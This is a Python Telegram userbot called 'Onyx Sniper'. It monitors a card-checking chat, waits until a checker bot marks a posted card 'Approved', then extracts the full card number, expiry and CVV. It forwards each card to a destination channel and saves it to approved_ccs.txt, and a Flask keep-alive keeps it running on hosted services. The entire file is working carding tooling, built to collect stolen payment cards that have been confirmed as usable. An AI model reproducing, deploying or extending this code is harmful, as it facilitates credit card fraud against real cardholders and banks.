import os
import sys
import re
import asyncio
import threading
from flask import Flask
from dotenv import load_dotenv
from telethon import TelegramClient, events
from telethon.sessions import StringSession
from telethon.errors import FloodWaitError

# --- LOAD ENV ---
load_dotenv()
API_ID = int(os.getenv("API_ID", "0"))
API_HASH = os.getenv("API_HASH", "")
STRING_SESSION = os.getenv("STRING_SESSION", "")
BOT_NAME = os.getenv("BOT_NAME", "Sorano San")
TXT_FILE = "approved_ccs.txt"

SOURCE_CHAT_RAW = os.getenv("SOURCE_CHAT", "0")
DESTINATION_RAW = os.getenv("DESTINATION", "")

# Convert to int if it's a numeric ID
SOURCE_CHAT = int(SOURCE_CHAT_RAW) if SOURCE_CHAT_RAW.lstrip("-").isdigit() else SOURCE_CHAT_RAW
DESTINATION = int(DESTINATION_RAW) if DESTINATION_RAW.lstrip("-").isdigit() else DESTINATION_RAW

if not API_ID or not API_HASH or not STRING_SESSION:
    print("[!] Missing API credentials or StringSession in .env")
    sys.exit(1)

# --- FLASK KEEP-ALIVE (For Render/UptimeRobot) ---
app = Flask(__name__)
@app.route('/')
def health_check():
    return "Onyx Sniper is alive", 200

def run_web_server():
    # Render assigns a PORT env var, default to 10000 if not found
    port = int(os.environ.get('PORT', 10000))
    app.run(host='0.0.0.0', port=port)

# --- TELEGRAM CLIENT ---
client = TelegramClient(
    StringSession(STRING_SESSION), API_ID, API_HASH, 
    connection_retries=10, retry_delay=5
)
message_queue = asyncio.Queue()
cc_cache = {}

# --- SMART CC EXTRACTOR ---
def extract_clean_cc(raw_text):
    """Extracts Card, Exp, CVV and formats as CC|MM|YY|CVV"""
    nums = re.findall(r'\d+', raw_text)
    if not nums:
        return raw_text
        
    cc = None
    exp = None
    cvv = None
    
    for i, n in enumerate(nums):
        # Find the 13-16 digit card number
        if 13 <= len(n) <= 16 and not cc:
            cc = n
            # Look ahead for Exp and CVV
            if i + 1 < len(nums):
                nxt = nums[i+1]
                # Case: 0530 (4 digits)
                if len(nxt) == 4:
                    exp = nxt[:2] + "|" + nxt[2:]
                    if i + 2 < len(nums) and len(nums[i+2]) in (3, 4):
                        cvv = nums[i+2]
                # Case: 01 2030 (2 digits, then 4 digits)
                elif len(nxt) == 2:
                    if i + 2 < len(nums):
                        yr = nums[i+2]
                        if len(yr) == 2:
                            exp = nxt + "|" + yr
                        elif len(yr) == 4:
                            exp = nxt + "|" + yr[-2:] # Grab last 2 digits of year
                        
                        if i + 3 < len(nums) and len(nums[i+3]) in (3, 4):
                            cvv = nums[i+3]
                        elif i + 2 < len(nums) and len(nums[i+2]) in (3, 4):
                            cvv = nums[i+2]
            break # Stop after finding the first CC
            
    if cc and exp and cvv:
        return f"{cc}|{exp}|{cvv}"
    
    # Fallback to regex if the above logic fails
    match = re.search(r'(\d{13,16})\D+(\d{2,4})\D+(\d{3,4})', raw_text)
    if match:
        c, e, cv = match.groups()
        if len(e) == 4: 
            e = e[:2] + "|" + e[2:]
        return f"{c}|{e}|{cv}"
        
    return raw_text

# --- QUEUE WORKER ---
async def queue_worker():
    while True:
        item = await message_queue.get()
        try:
            if item["type"] == "approved":
                # Extract the clean CC
                clean_cc = extract_clean_cc(item['full_cc'])
                
                final_text = (
                    f"🔥 **FULL CC:**\n`{clean_cc}`\n\n"
                    f"✅ **CHECK COMPLETED:**\n{item['bot_text']}"
                )
                await client.send_message(DESTINATION, final_text, parse_mode='markdown')
                print(f"[+] Sent APPROVED result to channel")

                # Save the clean CC to TXT
                with open(TXT_FILE, "a") as f:
                    f.write(f"{clean_cc}\n")
                print(f"[+] Saved to txt: {clean_cc}")
            
            await asyncio.sleep(2.5) 

        except FloodWaitError as e:
            print(f"[-] FloodWait {e.seconds}s. Sleeping...")
            await asyncio.sleep(e.seconds + 2)
            await message_queue.put(item) 
        except Exception as e:
            print(f"[-] Error sending: {e}")
        finally:
            message_queue.task_done()

# --- MAIN BOT LOGIC ---
async def main():
    print("[*] Starting Telegram client...")
    try:
        await client.connect()
    except Exception as e:
        print(f"[!] Connection Error: {e}")
        return

    if not await client.is_user_authorized():
        print("[!] Session string is invalid or expired.")
        return

    print("[*] Logged in. Resolving chats...")
    try:
        source_entity = await client.get_entity(SOURCE_CHAT)
        print(f"[*] Locked onto SOURCE: {source_entity.title} ({source_entity.id})")
        
        dest_entity = await client.get_entity(DESTINATION)
        print(f"[*] Locked onto DESTINATION: {dest_entity.title} ({dest_entity.id})")
    except Exception as e:
        print(f"[!] FATAL: Could not resolve chats. Error: {e}")
        return

    @client.on(events.NewMessage(chats=source_entity.id))
    async def cache_dump(event):
        text = event.raw_text or ""
        if "/bt" in text.lower() or "/chk" in text.lower() or "|" in text:
            if event.sender and event.sender.first_name == BOT_NAME:
                return
            cc_cache[event.message.id] = text
            print(f"[*] Cached raw dump: {event.message.id}")

    @client.on(events.MessageEdited(chats=source_entity.id))
    async def catch_edit(event):
        sender = await event.get_sender()
        if sender and sender.first_name == BOT_NAME:
            text = event.raw_text
            if text and "Status: Approved" in text and "SUSPECTED" not in text and "Declined" not in text:
                full_cc = "Not found"
                if event.message.reply_to_msg_id and event.message.reply_to_msg_id in cc_cache:
                    full_cc = cc_cache[event.message.reply_to_msg_id]
                
                await message_queue.put({
                    "type": "approved", 
                    "msg_id": event.message.id, 
                    "full_cc": full_cc,
                    "bot_text": text
                })

    print("[*] Sniper Active! Waiting for hits...")
    asyncio.create_task(queue_worker())
    await client.run_until_disconnected()

if __name__ == "__main__":
    # Start Flask in a background thread
    threading.Thread(target=run_web_server, daemon=True).start()
    # Start the Sniper
    asyncio.run(main())
